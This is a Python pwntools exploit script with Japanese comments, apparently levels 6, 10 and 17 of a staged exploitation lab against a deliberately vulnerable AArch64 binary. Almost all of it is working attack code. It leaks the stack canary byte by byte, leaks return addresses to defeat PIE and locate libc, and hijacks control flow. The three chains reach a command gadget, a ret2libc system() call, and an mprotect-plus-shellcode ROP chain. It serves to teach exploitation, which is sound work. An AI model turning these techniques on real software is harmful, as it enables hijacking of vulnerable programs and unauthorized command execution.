"""read() リーク系の段階（6 / 10 / 17）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから

def run_level6() -> bool:
    """read() 版: canary を漏らして戻し、x30 から PIE を漏らし、乗っ取る。

    1) 257 バイト（LSB を 0x41）で canary[1..7] を漏らす
    2) 272 バイト（LSB を非ゼロのまま、x29 を 'B'*8 で埋める）で puts を x30 まで届かせ、
       x30（= main+0xc への戻り先 = PIE）を漏らす。x29 の上位ゼロで puts が止まるのを避けるのが要点
    3) 257 バイトを 0x00 終端で送って canary の LSB を戻す
    4) canary を保ったまま x30 を gadget に差し替えて execve
    """
    elf = ELF("./hello_aarch64_read", checksec=False)
    win_off = elf.symbols["gadget_exec_cmd"]
    
    for attempt in range(1, 21):
        io = process("./hello_aarch64_read", stdout=PIPE)

        io.send(b"A" * 256 + b"\x41")          # 1) canary[1..7]
        out = recv_leak(io)
        if len(out) < 270:
            io.close()
            continue
        canary = b"\x00" + out[257:257 + 7]

        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)   # 2) x30 まで届かせる
        out2 = recv_leak(io)
        l2 = out2[272:]
        if len(l2) < 6:
            io.close()
            continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        io.send(b"A" * 256 + b"\x00")          # 3) canary の LSB を戻す
        recv_leak(io)

        io.send(b"A" * 256 + canary + b"B" * 8 + p64(pie + win_off))   # 4) 乗っ取り
        io.shutdown("send")
        try:
            out3 = io.recvall(timeout=5).decode(errors="replace")
        except Exception:
            out3 = ""
        log.success(f"canary={canary.hex()} pie={pie:#x} (attempt {attempt})")
        print(out3[-300:])
        return "PWNED_AARCH64" in out3
    return False


def run_level10() -> bool:
    """read() から libc を漏らして ret2libc。x86_64 版 Lv3 の「libc に落とす」に相当する。

    1) 257 バイトで canary[1..7] と x29（スタック）を同時に漏らす（13 バイト）
       x29 は main のフレームポインタで、buf = x29 + 8
    2) 272 バイトで x30（PIE）を漏らす
    3) 288 バイトで buf+288（main の保存 x30 = libc の戻り先）を漏らす
    4) gadget_set_x0 で x0=buf（コマンド文字列）, x30=system にして system(cmd) を呼ぶ
    """
    elf = ELF("./hello_aarch64_read", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    cmd = b"id; uname -m; echo PWNED_LIBC_AARCH64"

    for attempt in range(1, 21):
        io = process("./hello_aarch64_read", stdout=PIPE)

        # 1) canary + x29
        io.send(b"A" * 256 + b"\x41")
        leak = recv_leak(io)[257:]
        if len(leak) < 13:
            io.close()
            continue
        canary = b"\x00" + leak[:7]
        # スタック上のバッファを指す必要はない。引数はバイナリ内の文字列（.data の
        # cmd_rop）を使う。x29 はログ用に読むだけ。
        buf = int.from_bytes(leak[7:13], "little")

        # 2) x30 -> PIE
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
        l2 = recv_leak(io)[272:]
        if len(l2) < 6:
            io.close()
            continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        # 3) buf+288 -> libc
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"C" * 8 + b"D" * 8 + b"E" * 8)
        l3 = recv_leak(io)[288:]
        if len(l3) < 6:
            io.close()
            continue
        libc_base = int.from_bytes(l3[:6], "little") - LIBC_RET_OFF
        if libc_base & 0xFFF or libc_base == 0:
            log.failure(f"libc ベースがページ境界に乗らない（0x{l3.hex()}）。LIBC_RET_OFF がこの libc と合っていない")
            io.close()
            continue

        # vuln の epilogue 直後の sp は buf+280 で 16 バイト境界に乗っているので、
        # 素の ldp（+16）を使えば system も境界どおりに呼べる。
        win = pie + elf.symbols["gadget_set_x0"]
        cmd_addr = pie + elf.symbols["cmd_rop"]
        payload = (b"A" * 256 + canary + b"B" * 8 + p64(win)
                   + p64(cmd_addr) + p64(libc_base + libc.symbols["system"]))
        log.success(f"canary={canary.hex()} pie={pie:#x} libc={libc_base:#x} cmd={cmd_addr:#x} (attempt {attempt})")

        io.send(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-200:])
        # 注意: コマンド文字列は vuln 側が echo するので、それを判定に使うと
        # system が走っていなくても通ってしまう。id の出力（uid=）で判定する。
        return "uid=" in out
    return False


def run_level17() -> bool:
    """mprotect で NX を実行時に外す。

    Lv3 は「NX があるとスタックのコードは動かない」で終わったが、ROP で
    mprotect(page, 0x1000, 7) を呼べば外せる。3 引数は既存のガジェットで足りる。
    スタックのページアドレスは Lv6 のリーク（保存 x29）から分かる。
    """
    elf = ELF("./hello_aarch64_read", checksec=False)
    sc = asm("""
        adr x1, msg
        mov x0, #1
        mov x2, #22
        mov x8, #64
        svc #0
        mov x0, #0
        mov x8, #93
        svc #0
    msg:
        .ascii "PWNED_MPROTECT_AARCH64"
    """)

    for attempt in range(1, 16):
        io = process("./hello_aarch64_read", stdout=PIPE)
        io.send(b"A" * 256 + b"\x41")                       # canary の LSB 以外を漏らす
        l1 = recv_leak(io)
        if len(l1) < 270:
            io.close(); continue
        leak = l1[257:]
        if len(leak) < 13:
            io.close(); continue
        canary = b"\x00" + leak[:7]
        x29 = int.from_bytes(leak[7:13], "little")          # 保存 x29 = buf+264
        io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)  # こんどは x30 まで届かせる
        l2 = recv_leak(io)[272:]
        if len(l2) < 6:
            io.close(); continue
        pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
        if pie & 0xFFF or pie == 0:
            io.close(); continue

        # mprotect はページ単位なので、チェーンがページ境界を跨ぐ場合に備えて
        # 次のページも一緒に外す。跨いでいなければ 2 回目は ENOMEM で無害。
        page = x29 & ~0xFFF
        g = lambda n: pie + elf.symbols[n]

        def args(p):
            return (p64(p) + p64(g("gadget_set_x1")) + p64(0x1000)
                    + p64(g("gadget_set_x2")) + p64(7)
                    + p64(g("gadget_set_x8")) + p64(226))      # __NR_mprotect

        chain = (p64(g("gadget_set_x0")) + args(page) + p64(g("gadget_svc_next"))
                 + p64(g("gadget_set_x0")) + p64(0)             # ldp が 16 バイト食うぶんの埋め
                 + args(page + 0x1000)
                 + p64(g("gadget_svc_jmp_sp")) + sc)
        log.success(f"page={page:#x} pie={pie:#x} sc={x29 - 264 + 272 + len(chain) - len(sc):#x} (attempt {attempt})")
        io.send(b"A" * 256 + canary + b"B" * 8 + chain)
        # vuln() は read が 0 を返すまでループするので、EOF を送らないと戻ってこない
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-160:])
        return "PWNED_MPROTECT_AARCH64" in out
    return False
